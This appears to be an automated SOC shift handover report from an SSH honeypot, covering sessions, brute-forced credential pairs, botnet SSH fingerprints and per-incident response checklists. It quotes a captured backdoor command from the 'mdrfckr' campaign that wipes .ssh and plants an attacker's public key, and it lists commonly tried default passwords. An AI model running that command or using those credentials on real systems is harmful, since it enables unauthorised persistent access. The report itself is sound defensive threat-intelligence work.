# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-20 |
| **Generated At** | 2026-12-20T16:32:47Z |
| **Shift Time** | 16:32 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **330** |
| Confirmed Threats | **293** |
| False Positives Filtered | **37** (11.2%) |
| Unique Attacker IPs | **144** |
| Countries of Origin | **39** |
| High Severity Cases | **209** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **121** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **784** |
| Unique Credential Pairs | **645** |
| Unique Usernames | **477** |
| Unique Passwords | **544** |
| Successful Auth Pairs | **726** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 215 |
| `admin` | 25 |
| `telecomadmin` | 18 |
| `test` | 12 |
| `GET / HTTP/1.1` | 5 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `admintelecom` | 18 |
| `admin` | 15 |
| `test` | 12 |
| `Admin@1234` | 12 |
| `12345678` | 8 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `telecomadmin` | `admintelecom` | 18 |
| `test` | `test` | 12 |
| `admin` | `Admin@1234` | 12 |
| `admin` | `admin` | 10 |
| `root` | `12345678` | 6 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `telecomadmin` | `admintelecom` | `77.90.185.29` | 2026-12-20T02:06:17 |
| `root` | `LeitboGi0ro` | `144.22.238.238` | 2026-12-20T02:07:04 |
| `root` | `123@@@` | `144.22.238.238` | 2026-12-20T02:07:04 |
| `root` | `smo@@kkklss` | `144.22.238.238` | 2026-12-20T02:07:08 |
| `telecomadmin` | `admintelecom` | `80.94.95.118` | 2026-12-20T02:07:36 |
| `telecomadmin` | `admintelecom` | `10.0.0.73` | 2026-12-20T02:09:45 |
| `test` | `test` | `80.94.95.118` | 2026-12-20T02:11:03 |
| `admin` | `admin` | `80.94.95.118` | 2026-12-20T02:11:24 |
| `test` | `test` | `10.0.0.73` | 2026-12-20T02:11:24 |
| `admin` | `Admin@1234` | `10.0.0.73` | 2026-12-20T02:13:11 |
| `root` | `12345678` | `94.125.103.130` | 2026-12-20T02:13:19 |
| `admin` | `Admin@1234` | `77.90.185.29` | 2026-12-20T02:14:41 |
| `GET / HTTP/1.1` | `Host: 129.80.119.236:23` | `199.165.159.65` | 2026-12-20T02:24:03 |
| `root` | `qwerzxcv` | `170.239.255.181` | 2026-12-20T02:31:08 |
| `root` | `85i7yHTm44Fx` | `170.239.255.181` | 2026-12-20T02:31:09 |
| `admin` | `admin` | `10.0.0.73` | 2026-12-20T02:44:26 |
| `root` | `xc3511` | `45.198.224.192` | 2026-12-20T03:05:27 |
| `root` | `office` | `10.0.0.73` | 2026-12-20T03:20:29 |
| `admin` | `admin` | `35.206.136.135` | 2026-12-20T03:20:53 |
| `root` | `000000` | `92.118.39.75` | 2026-12-20T03:30:57 |
_… 706 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **330** |
| Sessions with Fingerprint | **23** |
| Unique HASSH Fingerprints | **23** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 177 |
| OpenSSH | 27 |
| Unknown | 11 |
| libssh | 4 |
| Nmap scanner | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 148 | 6 |
| `f02b0c462905...` | libssh-based | 24 | 24 |
| `7d01d047ace6...` | Mirai/variant | 12 | 2 |
| `084386fa7ae5...` | Mirai/variant | 6 | 4 |
| `dd9bcf093c35...` | Mirai/variant | 3 | 3 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 148 | 6 | Mirai/variant |
| `f02b0c462905...` | OpenSSH | 24 | 24 | libssh-based |
| `7d01d047ace6...` | Go SSH scanner | 12 | 2 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 6 | 4 | Mirai/variant |
| `95420f9d932d...` | Unknown | 5 | 5 | — |
| `dd9bcf093c35...` | Unknown | 3 | 3 | Mirai/variant |
| `0a07365cc01f...` | Go SSH scanner | 3 | 2 | Generic scanner |
| `16443846184e...` | Go SSH scanner | 2 | 2 | Generic scanner |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **156** |
| Campaign Clusters | **1** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 2 | 2 | `T1021.004, T1078, T1082, T1592` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/loadavg
```
```
uptime
```
```
cat /proc/uptime
```
Source IPs: `108.174.146.228`, `129.121.145.187`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **144** |
| Unique ASNs | **82** |
| High-Risk ASNs | **63** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 26 | HIGH |
| `AS25369` | Hydra Communications Ltd | 8 | HIGH |
| `AS396982` | Google LLC | 6 | LOW |
| `AS15169` | Google LLC | 6 | HIGH |
| `AS14061` | DigitalOcean, LLC | 6 | HIGH |
| `AS398324` | Censys, Inc. | 3 | HIGH |
| `AS269897` | C Y M INTERNET S.R.L. | 3 | MEDIUM |
| `AS8075` | Microsoft Corporation | 3 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (206)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-42b6d2d97248

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-20 02:06 |
| **Last Seen** | 2026-12-20 02:06 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:06:17` | `cowrie.session.connect` |
| `2026-12-20 02:06:17` | `cowrie.client.version` |
| `2026-12-20 02:06:17` | `cowrie.client.kex` |
| `2026-12-20 02:06:17` | `cowrie.login.success` |
| `2026-12-20 02:06:17` | `cowrie.direct-tcpip.request` |
| `2026-12-20 02:06:17` | `cowrie.direct-tcpip.ja4` |
| `2026-12-20 02:06:17` | `cowrie.direct-tcpip.data` |
| `2026-12-20 02:06:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-163c74b3c470

| Field | Detail |
|---|---|
| **Source IP** | `144.22.238[.]238` |
| **First Seen** | 2026-12-20 02:07 |
| **Last Seen** | 2026-12-20 02:07 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:07:03` | `cowrie.session.connect` |
| `2026-12-20 02:07:03` | `cowrie.client.version` |
| `2026-12-20 02:07:03` | `cowrie.client.kex` |
| `2026-12-20 02:07:04` | `cowrie.login.success` |
| `2026-12-20 02:07:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `144.22.238[.]238` to AbuseIPDB if not already reported
- [ ] Block `144.22.238[.]238` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b96fbc1906ca

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-20 02:07 |
| **Last Seen** | 2026-12-20 02:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:07:36` | `cowrie.session.connect` |
| `2026-12-20 02:07:36` | `cowrie.client.version` |
| `2026-12-20 02:07:36` | `cowrie.client.kex` |
| `2026-12-20 02:07:36` | `cowrie.login.success` |
| `2026-12-20 02:07:37` | `cowrie.direct-tcpip.request` |
| `2026-12-20 02:07:37` | `cowrie.direct-tcpip.ja4` |
| `2026-12-20 02:07:37` | `cowrie.direct-tcpip.data` |
| `2026-12-20 02:07:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d1982ea5edc0

| Field | Detail |
|---|---|
| **Source IP** | `94.125.103[.]130` |
| **First Seen** | 2026-12-20 02:13 |
| **Last Seen** | 2026-12-20 02:13 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:13:18` | `cowrie.session.connect` |
| `2026-12-20 02:13:18` | `cowrie.client.version` |
| `2026-12-20 02:13:18` | `cowrie.client.kex` |
| `2026-12-20 02:13:19` | `cowrie.login.success` |
| `2026-12-20 02:13:19` | `cowrie.direct-tcpip.request` |
| `2026-12-20 02:13:19` | `cowrie.direct-tcpip.ja4h` |
| `2026-12-20 02:13:19` | `cowrie.direct-tcpip.data` |
| `2026-12-20 02:13:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `94.125.103[.]130` to AbuseIPDB if not already reported
- [ ] Block `94.125.103[.]130` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-905dbe09b781

| Field | Detail |
|---|---|
| **Source IP** | `199.165.159[.]65` |
| **First Seen** | 2026-12-20 02:24 |
| **Last Seen** | 2026-12-20 02:24 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:83.0) Gecko/20100101 Firefox/83.0, Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:24:03` | `cowrie.session.connect` |
| `2026-12-20 02:24:03` | `cowrie.login.success` |
| `2026-12-20 02:24:03` | `cowrie.session.params` |
| `2026-12-20 02:24:03` | `cowrie.command.input` |
| `2026-12-20 02:24:03` | `cowrie.command.input` |
| `2026-12-20 02:24:03` | `cowrie.command.failed` |
| `2026-12-20 02:24:03` | `cowrie.command.input` |
| `2026-12-20 02:24:03` | `cowrie.command.failed` |
| `2026-12-20 02:24:03` | `cowrie.command.input` |
| `2026-12-20 02:24:03` | `cowrie.log.closed` |
| `2026-12-20 02:24:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `199.165.159[.]65` to AbuseIPDB if not already reported
- [ ] Block `199.165.159[.]65` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fad09f64aa50

| Field | Detail |
|---|---|
| **Source IP** | `170.239.255[.]181` |
| **First Seen** | 2026-12-20 02:31 |
| **Last Seen** | 2026-12-20 02:31 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 02:31:07` | `cowrie.session.connect` |
| `2026-12-20 02:31:07` | `cowrie.client.version` |
| `2026-12-20 02:31:07` | `cowrie.client.kex` |
| `2026-12-20 02:31:08` | `cowrie.login.success` |
| `2026-12-20 02:31:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `170.239.255[.]181` to AbuseIPDB if not already reported
- [ ] Block `170.239.255[.]181` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8a21e70bfb93

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-20 03:05 |
| **Last Seen** | 2026-12-20 03:05 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:05:26` | `cowrie.session.connect` |
| `2026-12-20 03:05:27` | `cowrie.login.success` |
| `2026-12-20 03:05:27` | `cowrie.session.params` |
| `2026-12-20 03:05:27` | `cowrie.command.input` |
| `2026-12-20 03:05:27` | `cowrie.command.input` |
| `2026-12-20 03:05:31` | `cowrie.log.closed` |
| `2026-12-20 03:05:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-0fe9ff7b8259

| Field | Detail |
|---|---|
| **Source IP** | `35.206.136[.]135` |
| **First Seen** | 2026-12-20 03:20 |
| **Last Seen** | 2026-12-20 03:20 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:20:50` | `cowrie.session.connect` |
| `2026-12-20 03:20:50` | `cowrie.client.version` |
| `2026-12-20 03:20:50` | `cowrie.client.kex` |
| `2026-12-20 03:20:53` | `cowrie.login.success` |
| `2026-12-20 03:20:53` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.136[.]135` to AbuseIPDB if not already reported
- [ ] Block `35.206.136[.]135` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-293e1944e059

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:30 |
| **Last Seen** | 2026-12-20 03:31 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3b1449a00f8ea9fc9bea9078c893fbd9_small_control'"'"' '"'"'check_3b1449a00f8ea9fc9bea9078c893fbd9'"'"'', printf '\n%s|%s\n' 'check_3b1449a00f8ea9fc9bea9078c893fbd9_small_control' 'check_3b1449a00f8ea9fc9bea9078c893fbd9', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_3b1449a00f8ea9fc9bea9078c893fbd9_small_math'"'"' "$((170*20+90))"', (170*20+90, printf '\n%s|%s\n' 'check_3b1449a00f8ea9fc9bea9078c893fbd9_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:30:53` | `cowrie.session.connect` |
| `2026-12-20 03:30:54` | `cowrie.client.version` |
| `2026-12-20 03:30:54` | `cowrie.client.kex` |
| `2026-12-20 03:30:57` | `cowrie.login.success` |
| `2026-12-20 03:30:59` | `cowrie.client.size` |
| `2026-12-20 03:31:00` | `cowrie.session.params` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| `2026-12-20 03:31:01` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-03799caedbf1

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:33 |
| **Last Seen** | 2026-12-20 03:33 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_41884685a28a3ac0a1d8416b455b16ec_small_control'"'"' '"'"'check_41884685a28a3ac0a1d8416b455b16ec'"'"'', printf '\n%s|%s\n' 'check_41884685a28a3ac0a1d8416b455b16ec_small_control' 'check_41884685a28a3ac0a1d8416b455b16ec', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_41884685a28a3ac0a1d8416b455b16ec_small_math'"'"' "$((825*216+93))"', (825*216+93, printf '\n%s|%s\n' 'check_41884685a28a3ac0a1d8416b455b16ec_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:33:24` | `cowrie.session.connect` |
| `2026-12-20 03:33:25` | `cowrie.client.version` |
| `2026-12-20 03:33:25` | `cowrie.client.kex` |
| `2026-12-20 03:33:28` | `cowrie.login.success` |
| `2026-12-20 03:33:30` | `cowrie.client.size` |
| `2026-12-20 03:33:31` | `cowrie.session.params` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| `2026-12-20 03:33:32` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2cfee10316cd

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:35 |
| **Last Seen** | 2026-12-20 03:35 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e908f19775c5838fffe2ed1f3ee1578b_small_control'"'"' '"'"'check_e908f19775c5838fffe2ed1f3ee1578b'"'"'', printf '\n%s|%s\n' 'check_e908f19775c5838fffe2ed1f3ee1578b_small_control' 'check_e908f19775c5838fffe2ed1f3ee1578b', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e908f19775c5838fffe2ed1f3ee1578b_small_math'"'"' "$((834*406+2))"', (834*406+2, printf '\n%s|%s\n' 'check_e908f19775c5838fffe2ed1f3ee1578b_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:35:49` | `cowrie.session.connect` |
| `2026-12-20 03:35:49` | `cowrie.client.version` |
| `2026-12-20 03:35:49` | `cowrie.client.kex` |
| `2026-12-20 03:35:53` | `cowrie.login.success` |
| `2026-12-20 03:35:55` | `cowrie.client.size` |
| `2026-12-20 03:35:56` | `cowrie.session.params` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| `2026-12-20 03:35:56` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e1190b9bb74b

| Field | Detail |
|---|---|
| **Source IP** | `121.54.165[.]62` |
| **First Seen** | 2026-12-20 03:36 |
| **Last Seen** | 2026-12-20 03:36 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:36:28` | `cowrie.session.connect` |
| `2026-12-20 03:36:28` | `cowrie.client.version` |
| `2026-12-20 03:36:28` | `cowrie.client.kex` |
| `2026-12-20 03:36:32` | `cowrie.login.success` |
| `2026-12-20 03:36:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.54.165[.]62` to AbuseIPDB if not already reported
- [ ] Block `121.54.165[.]62` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5dc42e24c63b

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:38 |
| **Last Seen** | 2026-12-20 03:38 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b176613ca460787e19076dd1a0d68ffd_small_control'"'"' '"'"'check_b176613ca460787e19076dd1a0d68ffd'"'"'', printf '\n%s|%s\n' 'check_b176613ca460787e19076dd1a0d68ffd_small_control' 'check_b176613ca460787e19076dd1a0d68ffd', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_b176613ca460787e19076dd1a0d68ffd_small_math'"'"' "$((566*118+35))"', (566*118+35, printf '\n%s|%s\n' 'check_b176613ca460787e19076dd1a0d68ffd_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:38:22` | `cowrie.session.connect` |
| `2026-12-20 03:38:23` | `cowrie.client.version` |
| `2026-12-20 03:38:23` | `cowrie.client.kex` |
| `2026-12-20 03:38:26` | `cowrie.login.success` |
| `2026-12-20 03:38:30` | `cowrie.client.size` |
| `2026-12-20 03:38:31` | `cowrie.session.params` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| `2026-12-20 03:38:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-893f0c6f61a2

| Field | Detail |
|---|---|
| **Source IP** | `45.61.187[.]220` |
| **First Seen** | 2026-12-20 03:39 |
| **Last Seen** | 2026-12-20 03:39 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:39:16` | `cowrie.session.connect` |
| `2026-12-20 03:39:16` | `cowrie.client.version` |
| `2026-12-20 03:39:16` | `cowrie.client.kex` |
| `2026-12-20 03:39:17` | `cowrie.login.success` |
| `2026-12-20 03:39:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.61.187[.]220` to AbuseIPDB if not already reported
- [ ] Block `45.61.187[.]220` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-72c9c2525d1b

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-20 03:41 |
| **Last Seen** | 2026-12-20 03:41 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c9d6a6f0dda28b4181b07f7c7c152c3d_small_control'"'"' '"'"'check_c9d6a6f0dda28b4181b07f7c7c152c3d'"'"'', printf '\n%s|%s\n' 'check_c9d6a6f0dda28b4181b07f7c7c152c3d_small_control' 'check_c9d6a6f0dda28b4181b07f7c7c152c3d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c9d6a6f0dda28b4181b07f7c7c152c3d_small_math'"'"' "$((824*124+67))"', (824*124+67, printf '\n%s|%s\n' 'check_c9d6a6f0dda28b4181b07f7c7c152c3d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:41:14` | `cowrie.session.connect` |
| `2026-12-20 03:41:15` | `cowrie.client.version` |
| `2026-12-20 03:41:15` | `cowrie.client.kex` |
| `2026-12-20 03:41:20` | `cowrie.login.success` |
| `2026-12-20 03:41:22` | `cowrie.client.size` |
| `2026-12-20 03:41:22` | `cowrie.session.params` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| `2026-12-20 03:41:24` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f10672fbc6cd

| Field | Detail |
|---|---|
| **Source IP** | `197.248.178[.]226` |
| **First Seen** | 2026-12-20 03:41 |
| **Last Seen** | 2026-12-20 03:41 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-20 03:41:25` | `cowrie.session.connect` |
| `2026-12-20 03:41:25` | `cowrie.client.version` |
| `2026-12-20 03:41:25` | `cowrie.client.kex` |
| `2026-12-20 03:41:27` | `cowrie.login.success` |
| `2026-12-20 03:41:29` | `cowrie.session.closed` |

